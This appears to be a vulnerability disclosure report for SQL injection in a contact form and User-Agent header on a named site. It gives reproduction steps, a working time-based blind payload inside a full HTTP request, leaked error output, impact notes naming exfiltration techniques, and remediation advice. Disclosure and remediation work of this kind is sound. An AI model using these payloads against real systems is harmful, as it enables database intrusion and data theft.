## Title
KrazePlanet - Error-Based and Time-Based Blind SQL Injection in Contact Form and `User-Agent` Header (`INSERT` Query)

## Description
**Affected URL:** https://stats.pwnedbox.site/index.php

A SQL Injection vulnerability exists in the **Send us a Message** contact submission endpoint (`POST /index.php`, `action=send_message`) on `stats.pwnedbox.site`. When a user submits the contact form, the backend concatenates both the form POST parameters (`full_name`, `email`, `phone`, `service_inquiry`, `budget`, `timeline`, `message`) and the HTTP `User-Agent` request header directly into a MariaDB `INSERT INTO` SQL statement inside `/opt/lampp/htdocs/subdomains/stats/index.php` (line `171`) without parameterization or escaping. Submitting a single quote (`'`) in the contact form triggers an uncaught `mysqli_sql_exception` syntax error revealing the internal query structure and filesystem path, and injecting a time-based blind SQL injection payload into the `User-Agent` header (`1'XOR(select(1)from(select(sleep(10)))a)XOR'Z`) confirms arbitrary SQL execution by delaying the server response by `10,350` milliseconds (`~10.4` seconds).

## Steps to Reproduce
1. Navigate to `https://stats.pwnedbox.site/`, fill out the **Send us a Message** form with a single quote appended to the inputs (e.g., `rtjjjjrt'` in **Full Name**, `5551113333'` in **Phone**, and `oskjbuhe9'` in **Message**), and submit the form.
2. Observe the uncaught MariaDB syntax error (`mysqli_sql_exception`) returned at `https://stats.pwnedbox.site/index.php`, exposing `/opt/lampp/htdocs/subdomains/stats/index.php` on line `171` (`INSERT INTO kra...`).
3. Capture a clean `POST /index.php` (`action=send_message`) request in Burp Suite Repeater and append `'XOR(select(1)from(select(sleep(10)))a)XOR'Z` to the `User-Agent` header.
4. Send the modified request and observe in the bottom-right status bar of Burp Repeater that the server response takes `10,350 millis` (`cfOrigin;dur=10339` ms) to return, confirming arbitrary SQL execution inside the `INSERT` statement.

## POC (Proof of Concept)
**Target Endpoint:** `https://stats.pwnedbox.site/index.php`

**Error-Based Trigger Output (Contact Form Fields):**
```text
Fatal error: Uncaught mysqli_sql_exception: You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near 'admin@test.com', '+91 (IN) 5551113333'', 'Web Application Penetration Testing...' at line 2 in /opt/lampp/htdocs/subdomains/stats/index.php:171 Stack trace: #0 /opt/lampp/htdocs/subdomains/stats/index.php(171): mysqli_query(Object(mysqli), 'INSERT INTO kra...') #1 {main} thrown in /opt/lampp/htdocs/subdomains/stats/index.php on line 171
```

**Time-Based Blind SQLi HTTP Request (`User-Agent` Header):**
```http
POST /index.php HTTP/2
Host: stats.pwnedbox.site
Cookie: PHPSESSID=df34e466aad22270dc1c04877952065c
Content-Type: application/x-www-form-urlencoded
Content-Length: 225
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 1'XOR(select(1)from(select(sleep(10)))a)XOR'Z

action=send_message&full_name=gt&email=gt%40test.com&phone_country=%2B91+%28IN%29&phone=5551113333&service_inquiry=Mobile+App+Security+Assessment&budget=%245%2C000+-+%2415%2C000&timeline=Immediately+%2F+Urgent&message=djhk65k
```

**Response Timing & Error Confirmation:**
```http
HTTP/2 200 OK
Server-Timing: cfCacheStatus;desc="DYNAMIC"
Server-Timing: cfEdge;dur=4,cfOrigin;dur=10339
```
```html
<br />
<b>Fatal error</b>:  Uncaught mysqli_sql_exception: Truncated incorrect DOUBLE value: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 1' in <b>/opt/lampp/htdocs/subdomains/stats/index.php</b> on line <b>171</b><br />
```
*(Total response time: `10,350` milliseconds)*

**Visual Evidence:**
- KrazePlanet **Send us a Message** contact form (`stats.pwnedbox.site`) submitting single-quote payloads in **Full Name**, **Phone**, and **Message**.
  <img width="1647" height="997" alt="image" src="https://github.com/user-attachments/assets/952afca9-cfed-4d16-a286-dd2b02f83e03" /><br><br>

- Browser error response showing `Fatal error: Uncaught mysqli_sql_exception` with stack trace at `/opt/lampp/htdocs/subdomains/stats/index.php:171` (`INSERT INTO kra...`).
  <img width="1800" height="147" alt="image" src="https://github.com/user-attachments/assets/7c10646c-e6f5-4fd9-bbbb-87fcef6d5d3f" /><br><br>

- Burp Suite Repeater sending `POST /index.php` with `1'XOR(select(1)from(select(sleep(10)))a)XOR'Z` injected into the `User-Agent` header and recording a `10,350 millis` (`10.4s`) server delay.
  <img width="1916" height="976" alt="image" src="https://github.com/user-attachments/assets/7a24ed62-0fe7-4b2b-ad16-fbf812d8aa32" /><br>

  
## Impact
Because untrusted HTTP headers (`User-Agent`) and form POST parameters are concatenated directly into a backend `INSERT INTO` SQL query:
- **Unauthorized Database Exfiltration:** Attackers can extract sensitive data from the MariaDB database—including client contact submissions, administrator credentials, API keys, and internal tables—using error-based (`EXTRACTVALUE`/`UPDATEXML`) or time-based blind SQL injection subqueries inside the `INSERT` statement.
- **Database Manipulation & Server Compromise:** Depending on database user privileges, attackers can inject arbitrary rows, corrupt database tables, or leverage file-write primitives (`INTO OUTFILE`) against the web root (`/opt/lampp/htdocs/`).

## Remediation
1. **Use Prepared Statements (Parameterized Queries):** Refactor `/opt/lampp/htdocs/subdomains/stats/index.php` (line `171`) to use `mysqli_prepare()` or PDO prepared statements with bound parameters for all form fields and HTTP headers (`User-Agent`, IP metadata, etc.) rather than concatenating untrusted strings into the `INSERT INTO` query.
2. **Validate & Sanitize Input Fields:** Validate `email` using `filter_var($email, FILTER_VALIDATE_EMAIL)` and enforce length and character allowlists on all contact form fields and logged HTTP headers.
3. **Disable Verbose Error Reporting in Production:** Set `display_errors = Off` in `php.ini` and catch `mysqli_sql_exception` exceptions gracefully so internal server paths, line numbers, and SQL query fragments are never exposed to users.
